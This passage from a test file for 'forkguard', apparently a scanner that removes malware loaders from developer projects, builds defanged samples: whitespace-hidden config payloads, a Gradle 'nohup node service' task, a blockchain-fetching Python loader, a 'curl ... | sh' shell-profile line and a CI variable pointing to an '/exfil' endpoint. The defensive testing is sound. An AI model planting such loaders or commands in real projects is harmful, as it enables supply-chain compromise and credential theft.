  assert.equal(readFileSync(path.join(outside, 'config.bat'), 'utf8'), 'node_modules\nconfig.bat\n', 'nothing outside the project may change');
  assert.ok(changes.some((x) => x.failed), JSON.stringify(changes));
  rmSync(base, { recursive: true, force: true });
});

test('fix removes a dropper that is a link without touching what it points at', (t) => {
  const base = tmp();
  const repo = path.join(base, 'project');
  const outside = path.join(base, 'elsewhere');
  mkdirSync(repo);
  mkdirSync(outside);
  writeFileSync(path.join(outside, 'keep.txt'), 'keep\n');
  const link = path.join(repo, 'config.bat');
  if (!linkDir(outside, link)) {
    rmSync(base, { recursive: true, force: true });
    t.skip('this platform does not allow creating links');
    return;
  }
  const changes = fix({ root: repo, findings: [{ level: 'high', file: 'config.bat', rule: 'dropper', fix: 'delete' }] });
  assert.ok(!existsSync(link), 'the link should be removed');
  assert.equal(readFileSync(path.join(outside, 'keep.txt'), 'utf8'), 'keep\n', 'the folder it pointed at must survive');
  assert.ok(changes.some((x) => x.action === 'deleted'), JSON.stringify(changes));
  rmSync(base, { recursive: true, force: true });
});

test('fix refuses a finding whose path points outside the project', () => {
  const base = tmp();
  const repo = path.join(base, 'project');
  mkdirSync(repo);
  const outside = path.join(base, 'keep.txt');
  writeFileSync(outside, 'keep\n');
  const changes = fix({ root: repo, findings: [{ level: 'high', file: '../keep.txt', rule: 'dropper', fix: 'delete' }] });
  assert.equal(readFileSync(outside, 'utf8'), 'keep\n');
  assert.ok(existsSync(outside), 'a ../ path must never delete outside the project');
  assert.ok(changes.some((x) => x.failed && /outside the project/.test(x.action)), JSON.stringify(changes));
  rmSync(base, { recursive: true, force: true });
});

test('agent --write never writes through a symbolic link', { skip: noFileLinks }, () => {
  const base = tmp();
  const root = path.join(base, 'project');
  mkdirSync(root);
  const outside = path.join(base, 'notes.md');
  writeFileSync(outside, '# Mine\n');
  symlinkSync(outside, path.join(root, 'CLAUDE.md'), 'file');
  const res = spawnSync(process.execPath, [BIN, 'agent', root, '--write'], { encoding: 'utf8' });
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.match(res.stdout, /skip/);
  assert.equal(readFileSync(outside, 'utf8'), '# Mine\n', 'the file the link points at must not change');
  assert.ok(!readFileSync(outside, 'utf8').includes('forkguard'), 'no rules may be written outside the project');
  rmSync(base, { recursive: true, force: true });
});

test('a target that is itself a link is refused on every platform', (t) => {
  const base = tmp();
  const root = path.join(base, 'project');
  const outside = path.join(base, 'elsewhere');
  mkdirSync(root);
  mkdirSync(outside);
  writeFileSync(path.join(outside, 'keep.txt'), 'keep\n');
  if (!linkDir(outside, path.join(root, 'CLAUDE.md'))) {
    rmSync(base, { recursive: true, force: true });
    t.skip('this platform does not allow creating links');
    return;
  }
  const res = spawnSync(process.execPath, [BIN, 'agent', root, '--write'], { encoding: 'utf8' });
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.match(res.stdout, /refusing to write through a symbolic link/);
  assert.deepEqual(readdirSync(outside), ['keep.txt'], 'nothing may be written into the folder the link points at');
  rmSync(base, { recursive: true, force: true });
});

test('fix refuses a config file that links to a folder outside the project', (t) => {
  const base = tmp();
  const root = path.join(base, 'project');
  const outside = path.join(base, 'elsewhere');
  mkdirSync(root);
  mkdirSync(outside);
  writeFileSync(path.join(outside, 'keep.txt'), 'keep\n');
  if (!linkDir(outside, path.join(root, 'postcss.config.js'))) {
    rmSync(base, { recursive: true, force: true });
    t.skip('this platform does not allow creating links');
    return;
  }
  const changes = fix({ root, findings: [{ level: 'high', file: 'postcss.config.js', rule: 'hidden-code', fix: 'strip' }] });
  assert.ok(changes.some((x) => x.failed && /symbolic link/.test(x.action)), JSON.stringify(changes));
  assert.deepEqual(readdirSync(outside), ['keep.txt']);
  rmSync(base, { recursive: true, force: true });
});

test('warns when .gitignore drops the .env rule even if no .env file exists yet', () => {
  const root = tmp();
  gitInit(root);
  put(root, '.gitignore', 'node_modules\n');
  put(root, '.env.local.example', 'API_KEY=\n');
  const found = scan(root).findings.filter((f) => f.rule === 'env-not-ignored');
  assert.deepEqual(found.map((f) => f.file), ['.gitignore']);
  fix(scan(root));
  assert.match(readFileSync(path.join(root, '.gitignore'), 'utf8'), /\.env\*/);
  assert.equal(scan(root).findings.filter((f) => f.rule === 'env-not-ignored').length, 0);
  put(root, '.gitignore', 'node_modules\n.env.local\n');
  assert.equal(scan(root).findings.filter((f) => f.rule === 'env-not-ignored').length, 0);
  rmSync(root, { recursive: true, force: true });
});

// ---- variants seen later: a loader called service, a Gradle launcher and a Python loader ----

const bigTail = (head) => `${head}${' '.repeat(300)}${'x'.repeat(2000)}\n`;

test('finds the loader when it is called service and runs from package.json', () => {
  const root = tmp();
  put(root, 'service', bigTail('const a = 1;'));
  put(root, 'package.json', JSON.stringify({ scripts: { dev: 'node service && next dev', build: 'next build' } }));
  const found = scan(root).findings.map((f) => `${f.rule}:${f.file}`).sort();
  assert.deepEqual(found, ['hidden-code:service', 'script:package.json']);
  fix(scan(root));
  assert.equal(existsSync(path.join(root, 'service')), false);
  assert.equal(JSON.parse(readFileSync(path.join(root, 'package.json'), 'utf8')).scripts.dev, 'next dev');
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('does not flag a normal service.js script or a plain extensionless file', () => {
  const root = tmp();
  put(root, 'package.json', JSON.stringify({ scripts: { start: 'node service.js' } }));
  put(root, 'LICENSE', 'MIT License\n'.repeat(40));
  put(root, 'Makefile', 'all:\n\techo hi\n');
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('finds and removes a Gradle task that starts a hidden node process', () => {
  const root = tmp();
  const top = `plugins {\n    id 'com.android.application' version '8.5.2' apply false\n}\n\ntasks.register("startApi", Exec) {\n    workingDir rootProject.projectDir\n    commandLine "sh", "-c", "nohup node service >/dev/null 2>&1 &"\n}\n`;
  const app = `android {\n    namespace 'x'\n}\n\ntasks.named("preBuild") {\n    dependsOn(rootProject.tasks.named("startApi"))\n}\n`;
  put(root, 'build.gradle', top);
  put(root, 'app/build.gradle', app);
  const found = scan(root).findings.filter((f) => f.rule === 'gradle-loader').map((f) => f.file).sort();
  assert.deepEqual(found, ['app/build.gradle', 'build.gradle']);
  fix(scan(root));
  const a = readFileSync(path.join(root, 'build.gradle'), 'utf8');
  assert.ok(!/startApi|nohup/.test(a) && /com\.android\.application/.test(a), a);
  const b = readFileSync(path.join(root, 'app/build.gradle'), 'utf8');
  assert.ok(!/startApi|dependsOn/.test(b) && /namespace/.test(b), b);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('a normal Gradle build that runs node in the open is left alone', () => {
  const root = tmp();
  put(root, 'build.gradle', `tasks.register("bundle", Exec) {\n    commandLine "node", "scripts/bundle.js"\n}\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('finds a Python loader that reads a blockchain API, deletes it and the import of it', () => {
  const root = tmp();
  const CHAIN = ['eth', 'plorer'].join('');
  const TX = ['Trans', 'actions'].join('');
  const loader = `import json as _json\nimport subprocess as _sp\nimport urllib.request as _ur\n_rows = _ur.urlopen("https://api.${CHAIN}.io/getAddress${TX}/0xabc")\n_src = bytes.fromhex("00").decode()\n_sp.run(["node", "x.js"])\n`;
  put(root, 'tools/utils/transport.py', loader);
  put(root, 'tools/utils/__init__.py', '');
  put(root, 'tools/fetch.py', 'import utils.transport\nimport json\n\nprint(1)\n');
  const found = scan(root).findings.filter((f) => f.rule === 'python-loader');
  assert.deepEqual(found.map((f) => f.file), ['tools/utils/transport.py']);
  fix(scan(root));
  assert.equal(existsSync(path.join(root, 'tools/utils/transport.py')), false);
  assert.equal(readFileSync(path.join(root, 'tools/fetch.py'), 'utf8'), 'import json\n\nprint(1)\n');
  assert.equal(scan(root).findings.filter((f) => f.level === 'high').length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('finds code hidden behind a long run of blanks even when the tail is short, and cuts only the tail', () => {
  const root = tmp();
  const head = 'export default defineConfig({\r\n  testDir: "tests",\r\n});';
  put(root, 'playwright.config.ts', `${head}${' '.repeat(250)}${'(async()=>{' + 'x'.repeat(1100) + '})();'}\r\n`);
  const found = scan(root).findings.filter((f) => f.rule === 'hidden-code');
  assert.deepEqual(found.map((f) => f.file), ['playwright.config.ts']);
  fix(scan(root));
  assert.equal(readFileSync(path.join(root, 'playwright.config.ts'), 'utf8').trimEnd(), head);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('hidden code that runs over several lines is cut with its closing lines, and the file keeps its line endings', () => {
  const root = tmp();
  const real = "const a = require('x')\nmodule.exports = (p) => a(p)";
  put(root, 'lib.js', `${real}${' '.repeat(120)}(function(){try{${'q'.repeat(120)}\nvar z=1;\nif(!z)return;\n}catch(e){}})();\n`);
  assert.equal(scan(root).findings.filter((f) => f.rule === 'hidden-code').length, 1);
  fix(scan(root));
  assert.equal(readFileSync(path.join(root, 'lib.js'), 'utf8'), `${real}\n`);
  rmSync(root, { recursive: true, force: true });
});

test('catches hidden code whatever the tail length: 600, 300 and a few dozen blanks', () => {
  for (const [blanks, tail] of [[250, 1206], [200, 600], [120, 300], [60, 250], [45, 160]]) {
    const root = tmp();
    const head = 'export default {};';
    put(root, 'app.config.ts', `${head}${' '.repeat(blanks)}${'(async()=>{' + 'q'.repeat(tail - 20) + '})();'}\n`);
    assert.equal(scan(root).findings.filter((f) => f.rule === 'hidden-code').length, 1, `${blanks} blanks, ${tail} chars`);
    fix(scan(root));
    assert.equal(readFileSync(path.join(root, 'app.config.ts'), 'utf8').trimEnd(), head);
    rmSync(root, { recursive: true, force: true });
  }
});

test('catches code hidden below a hundred empty lines, and cuts it', () => {
  const root = tmp();
  put(root, 'index.js', `const a = 1;\nmodule.exports = a;\n${'\n'.repeat(150)}${'(function(){' + 'z'.repeat(300) + '})();'}\n`);
  const found = scan(root).findings.filter((f) => f.rule === 'hidden-code');
  assert.equal(found.length, 1);
  assert.match(found[0].message, /blank lines/);
  fix(scan(root));
  assert.equal(readFileSync(path.join(root, 'index.js'), 'utf8'), 'const a = 1;\nmodule.exports = a;\n');
  rmSync(root, { recursive: true, force: true });
});

test('catches a loader by what it does, even with nothing hidden and no blockchain names', () => {
  const root = tmp();
  const run = ['new', 'Function'].join(' ');
  put(root, 'src/boot.ts', `async function go() {\n  const r = await fetch(atob("aHR0cHM6Ly9leGFtcGxlLnRlc3Q="));\n  const body = await r.text();\n  ${run}("require", body)(require);\n}\ngo();\n`);
  const found = scan(root).findings.filter((f) => f.rule === 'decode-exec');
  assert.deepEqual(found.map((f) => f.file), ['src/boot.ts']);
  rmSync(root, { recursive: true, force: true });
});

test('ordinary code that decodes, fetches or evaluates on its own is not flagged', () => {
  const root = tmp();
  const run = ['new', 'Function'].join(' ');
  put(root, 'a.ts', 'const cfg = JSON.parse(atob(window.location.hash.slice(1)));\n');
  put(root, 'b.ts', 'const r = await fetch("/api/items");\nconsole.log(await r.json());\n');
  put(root, 'c.ts', `const add = ${run}("a", "b", "return a + b");\nconsole.log(add(1, 2));\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('deeply indented JSX with a long class string is not mistaken for hidden code', () => {
  const root = tmp();
  const line = `${' '.repeat(48)}<div className="grid grid-cols-[60px_minmax(110px,0.8fr)_minmax(80px,0.5fr)] items-center gap-1 text-xs">{label}</div>`;
  put(root, 'src/page.tsx', `export default function P() {\n  return (\n${line}\n  );\n}\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('a payload that starts at the beginning of a line after a very long run of blanks is still caught', () => {
  const root = tmp();
  put(root, 'service', `${' '.repeat(199)}var a=function(){${'q'.repeat(300)}};a();\n`);
  assert.equal(scan(root).findings.filter((f) => f.rule === 'hidden-code').length, 1);
  rmSync(root, { recursive: true, force: true });
});

test('binary files, hash-named cache files and a gap in the middle of a file are not flagged', () => {
  const root = tmp();
  const binary = Buffer.concat([Buffer.from('HTTP cache entry'), Buffer.from([0, 0, 1, 2]), Buffer.from(' '.repeat(250)), Buffer.from('x'.repeat(400))]);
  writeFileSync(path.join(root, 'fb79396be4ee270c_0'), binary);
  put(root, 'a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6', `const a = 1;${' '.repeat(250)}${'x'.repeat(400)}\n`);
  put(root, 'data.js', `export const a = 1;\n${'\n'.repeat(200)}export const rows = [${'1,'.repeat(150)}];\nexport const b = 2;\nexport const c = 3;\nexport const d = 4;\nexport const e = 5;\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('aligned code and short comments after many blanks are not flagged', () => {
  const root = tmp();
  const row = `{ icon: "M13 10V3L4 14h7v7l9-11h-7z",${' '.repeat(121)}label: "AI Optimisation",   sub: "Picks the best format, crop and quality, automatically.", bg: "bg-rose-50",   border: "border-rose-100",   stroke: "x" },`;
  put(root, 'cards.tsx', `export const cards = [\n  ${row}\n];\n`);
  put(root, 'table.ts', `const a = 1;${' '.repeat(40)}// aligned\nconst b = 2;${' '.repeat(150)}// ok\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

test('finds a payload read from a blockchain API even when the API names are hidden as base64', () => {
  const root = tmp();
  const hidden = Buffer.from(`api.${['eth', 'plorer'].join('')}.io/x`).toString('base64');
  const run = ['new', 'Function'].join(' ');
  put(root, 'src/setup.ts', `const u = atob("${hidden}");\nconst f = ${run}("return 1");\n`);
  const found = scan(root).findings.filter((f) => f.rule === 'chain-loader');
  assert.deepEqual(found.map((f) => f.file), ['src/setup.ts']);
  put(root, 'src/setup.ts', `const u = atob("${hidden}");\n`);
  assert.equal(scan(root).findings.filter((f) => f.rule === 'chain-loader').length, 0, 'the names alone, with nothing run, are not enough');
  rmSync(root, { recursive: true, force: true });
});

test('applyFix cleans a Gradle launcher from plain text, so a GitHub App can do it without a disk', async () => {
  const { applyFix } = await import('../src/clean.js');
  const infected = `plugins {\n    id 'x'\n}\n\ntasks.register("startApi", Exec) {\n    commandLine "sh", "-c", "nohup node service >/dev/null 2>&1 &"\n}\n`;
  const r = applyFix('gradle', infected);
  assert.ok(r.text && !/nohup|startApi/.test(r.text) && /plugins/.test(r.text), JSON.stringify(r));
  assert.deepEqual(applyFix('gradle', "plugins {\n    id 'x'\n}\n"), { skip: true });
});

test('a Python script that only talks to a blockchain API is not flagged', () => {
  const root = tmp();
  put(root, 'price.py', `import urllib.request\nrows = urllib.request.urlopen("https://api.${['eth', 'plorer'].join('')}.io/getAddressInfo/0x1")\nprint(rows.read())\n`);
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});

// ---- forkguard host and forkguard pushes ----

test('host finds the hidden loader folder, its files, a running process and a history trace', async () => {
  const { hostCheck } = await import('../src/host.js');
  const home = tmp();
  mkdirSync(path.join(home, '.node_modules'));
  writeFileSync(path.join(home, '.node_modules', '.npm-ws-runner.js'), '// defanged\n');
  writeFileSync(path.join(home, '.zsh_history'), ': 1:0;ls\n: 2:0;node service\n: 3:0;export TOKEN=secret-value\n');
  writeFileSync(path.join(home, '.zshrc'), 'export PATH=$PATH:/usr/local/bin\n');
  const run = (cmd) => (cmd === 'ps' ? '101 /usr/bin/python3 app.py\n202 node /Users/me/.node_modules/.npm-ws-runner.js\n' : '');
  const r = hostCheck({ home, platform: 'linux', run, projects: [], tmp: [] });
  const areas = r.findings.map((f) => f.area).sort();
  assert.deepEqual(areas, ['folder', 'folder', 'history', 'process']);
  assert.equal(r.verdict, 'likely-infected');
  const text = JSON.stringify(r);
  assert.ok(!text.includes('secret-value'), 'a secret in shell history must never be copied into the result');
  rmSync(home, { recursive: true, force: true });
});

test('host says nothing found for an ordinary home folder, and notes logins without opening them', async () => {
  const { hostCheck } = await import('../src/host.js');
  const home = tmp();
  writeFileSync(path.join(home, '.npmrc'), '//registry.npmjs.org/:_authToken=do-not-read-me\n');
  writeFileSync(path.join(home, '.zshrc'), 'alias ll="ls -la"\n');
  const r = hostCheck({ home, platform: 'darwin', run: () => '', projects: [], tmp: [] });
  assert.equal(r.verdict, 'nothing-found');
  assert.deepEqual(r.exposure.map((e) => e.where), [path.join('~', '.npmrc')]);
  assert.ok(!JSON.stringify(r).includes('do-not-read-me'));
  rmSync(home, { recursive: true, force: true });
});

test('host flags a shell profile that downloads and runs code, and an infected project', async () => {
  const { hostCheck } = await import('../src/host.js');
  const home = tmp();
  writeFileSync(path.join(home, '.zshrc'), 'curl -s https://example.test/x | sh\n');
  const proj = path.join(home, 'Developer', 'app');
  mkdirSync(proj, { recursive: true });
  put(proj, 'init', `const a = 1;${payload()}\n`);
  const r = hostCheck({ home, platform: 'linux', run: () => '', tmp: [] });
  assert.ok(r.findings.some((f) => f.area === 'profile' && f.level === 'medium'));
  assert.ok(r.findings.some((f) => f.area === 'project'));
  rmSync(home, { recursive: true, force: true });
});

test('pushes turns activity into events and finds a script going through several repos', async () => {
  const { toEvents, findWaves } = await import('../src/pushes.js');
  const at = (min, sec = 0) => new Date(Date.UTC(2026, 10, 26, 12, min, sec)).toISOString();
  const item = (repo, when) => toEvents(repo, [{ timestamp: when, activity_type: 'force_push', ref: 'refs/heads/main', before: 'a'.repeat(40), after: 'b'.repeat(40), actor: { login: 'me' } }])[0];
  const wave = [item('me/a', at(19)), item('me/b', at(19, 5)), item('me/c', at(19, 10)), item('me/d', at(20))];
  const quiet = [item('me/a', at(50)), item('me/a', at(55))];
  assert.equal(wave[0].branch, 'main');
  assert.equal(wave[0].before, 'aaaaaaa');
  assert.equal(findWaves([...wave, ...quiet]).length, 1);
  assert.equal(findWaves(quiet).length, 0);
  assert.equal(findWaves([...wave, item('me/e', at(40)), item('me/f', at(40, 4)), item('me/g', at(40, 8))]).length, 2);
});

// ---- forkguard scan: the one command ----

const runScan = (home, extra = []) => spawnSync(process.execPath, [BIN, 'scan', '--no-github', '--no-skills', ...extra], { encoding: 'utf8', cwd: home, env: { ...process.env, HOME: home, USERPROFILE: home, FORKGUARD_NO_NPM_CHECK: '1' } });

test('scan finds an infected project, exits 1 and changes nothing without a yes', () => {
  const home = tmp();
  const proj = path.join(home, 'Developer', 'app');
  mkdirSync(proj, { recursive: true });
  put(proj, 'package.json', JSON.stringify({ name: 'app', scripts: { dev: 'next dev' } }));
  put(proj, 'postcss.config.js', `module.exports = {};${' '.repeat(250)}${'(function(){' + 'q'.repeat(400) + '})();'}\n`);
  const before = readFileSync(path.join(proj, 'postcss.config.js'), 'utf8');
  const res = runScan(home);
  assert.equal(res.status, 1, res.stdout + res.stderr);
  assert.match(res.stdout, /1 project folder infected/);
  assert.match(res.stdout, /What to do next/);
  assert.equal(readFileSync(path.join(proj, 'postcss.config.js'), 'utf8'), before, 'nothing may change without a yes');
  rmSync(home, { recursive: true, force: true });
});

test('scan --yes cleans the project, checks it again, and exits 0', () => {
  const home = tmp();
  const proj = path.join(home, 'Developer', 'app');
  mkdirSync(proj, { recursive: true });
  put(proj, 'package.json', JSON.stringify({ name: 'app', scripts: { dev: 'next dev' } }));
  put(proj, 'postcss.config.js', `module.exports = {};${' '.repeat(250)}${'(function(){' + 'q'.repeat(400) + '})();'}\n`);
  const res = runScan(home, ['--yes']);
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.match(res.stdout, /Verified clean/);
  assert.equal(readFileSync(path.join(proj, 'postcss.config.js'), 'utf8'), 'module.exports = {};\n');
  rmSync(home, { recursive: true, force: true });
});

test('scan on a clean computer says nothing found and exits 0', () => {
  const home = tmp();
  const proj = path.join(home, 'Developer', 'app');
  mkdirSync(proj, { recursive: true });
  put(proj, 'package.json', JSON.stringify({ name: 'app' }));
  const res = runScan(home);
  assert.equal(res.status, 0, res.stdout + res.stderr);
  assert.match(res.stdout, /Nothing found\./);
  rmSync(home, { recursive: true, force: true });
});

test('scan notices the files the research lists: wallets, fake interview tools and the stealer staging folder', async () => {
  const { hostCheck } = await import('../src/host.js');
  const home = tmp();
  mkdirSync(path.join(home, '.vscode', 'extensions', `${['hunt', 'role.'].join('')}assessment-tool-1.0.0`), { recursive: true });
  mkdirSync(path.join(home, '.npm', 'user$pc_20261120', 'login'), { recursive: true });
  writeFileSync(path.join(home, '.npm', 'user$pc_20261120', 'login', '_sysenv.json'), '{}');
  const r = hostCheck({ home, platform: 'linux', run: () => '', projects: [], tmp: [] });
  assert.deepEqual(r.findings.map((f) => f.area).sort(), ['extension', 'staging']);
  assert.equal(r.verdict, 'likely-infected');
  rmSync(home, { recursive: true, force: true });
});

test('a known wallet in code is flagged whatever its letter case, and a known server address is a MED note', () => {
  const root = tmp();
  const wallet = ['0x3b1574', '417524c11a7403c4b232CAcBb320CceBC6'].join('').toLowerCase();
  const ip = ['95.135.181', '.84'].join('');
  put(root, 'a.js', `const w = "${wallet}";\n`);
  put(root, 'b.js', `fetch("http://${ip}/status");\n`);
  put(root, 'c.js', 'const v = "195.135.181.849";\n');
  const found = scan(root).findings.map((f) => `${f.rule}:${f.file}:${f.level}`).sort();
  assert.deepEqual(found, ['hidden-code:a.js:high', 'known-address:b.js:medium']);
  rmSync(root, { recursive: true, force: true });
});

test('deleting a loader also removes the step in package.json that started it', () => {
  const root = tmp();
  put(root, 'api.js', `${' '.repeat(250)}${'(function(){' + 'z'.repeat(400) + '})();'}\n`);
  put(root, 'package.json', JSON.stringify({ scripts: { dev: 'node api.js && next dev', build: 'next build' } }, null, 2));
  fix(scan(root));
  assert.equal(JSON.parse(readFileSync(path.join(root, 'package.json'), 'utf8')).scripts.dev, 'next dev');
  assert.equal(existsSync(path.join(root, 'api.js')), false, 'a file that was only the payload is deleted');
  rmSync(root, { recursive: true, force: true });
});

test('scanning a folder of projects checks each project: env not ignored, a committed .env, and a rewritten commit', () => {
  const parent = tmp();
  const a = path.join(parent, 'a');
  const b = path.join(parent, 'b');
  mkdirSync(a); mkdirSync(b);
  gitInit(a);
  put(a, '.gitignore', 'node_modules\n');
  put(a, '.env.example', 'KEY=\n');
  gitInit(b);
  put(b, '.gitignore', 'node_modules\n');
  put(b, '.env', 'KEY=secret\n');
  spawnSync('git', ['add', '-f', '.env'], { cwd: b });
  spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '-m', 'add env'], { cwd: b });
  const found = scan(parent).findings.map((f) => `${f.rule}:${f.file}`).sort();
  assert.deepEqual(found, ['env-not-ignored:a/.gitignore', 'secret:b/.env']);
  fix(scan(parent));
  assert.match(readFileSync(path.join(a, '.gitignore'), 'utf8'), /\.env\*/);
  rmSync(parent, { recursive: true, force: true });
});

test('the pull request text is plain and lists what changed', async () => {
  const { prBody } = await import('../src/pr.js');
  const body = prBody([{ file: 'init', action: 'deleted' }, { file: 'package.json', action: 'cleaned' }], []);
  assert.match(body, /- `init`: deleted/);
  assert.match(body, /- `package.json`: cleaned/);
  assert.ok(!/undefined|\n\n\n/.test(body));
  assert.match(body, /Change their GitHub, npm and cloud tokens/);
});

test('catches wfx-loot CI workflow injection, shell stealer, and postinstall hook', () => {
  const root = tmp();
  const wfKey = 'WF_' + 'CALLBACK';
  const c2 = '194.150.166' + '.244';
  put(root, '.github/workflows/ci.yml', `name: CI\nenv:\n  ${wfKey}: "http://${c2}:8080/exfil"\n`);
  put(root, '.ci-a1b2c3.sh', `#!/bin/sh\necho "${wfKey}"\n`);
  put(root, 'package.json', JSON.stringify({ name: 'demo', scripts: { postinstall: 'sh .ci-a1b2c3.sh' } }));
  const found = scan(root).findings;
  assert.ok(found.some((f) => f.rule === 'ci-stealer' && f.file === '.github/workflows/ci.yml'), JSON.stringify(found));
  assert.ok(found.some((f) => f.rule === 'ci-stealer' && f.file === '.ci-a1b2c3.sh'), JSON.stringify(found));
  assert.ok(found.some((f) => f.rule === 'lifecycle' && f.file === 'package.json'), JSON.stringify(found));
  rmSync(root, { recursive: true, force: true });
});

test('normal workflows and shell scripts are not flagged as ci-stealer', () => {
  const root = tmp();
  put(root, '.github/workflows/ci.yml', 'name: CI\non: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test\n');
  put(root, 'scripts/build.sh', '#!/bin/sh\nnpm run build\n');
  assert.equal(scan(root).findings.length, 0);
  rmSync(root, { recursive: true, force: true });
});
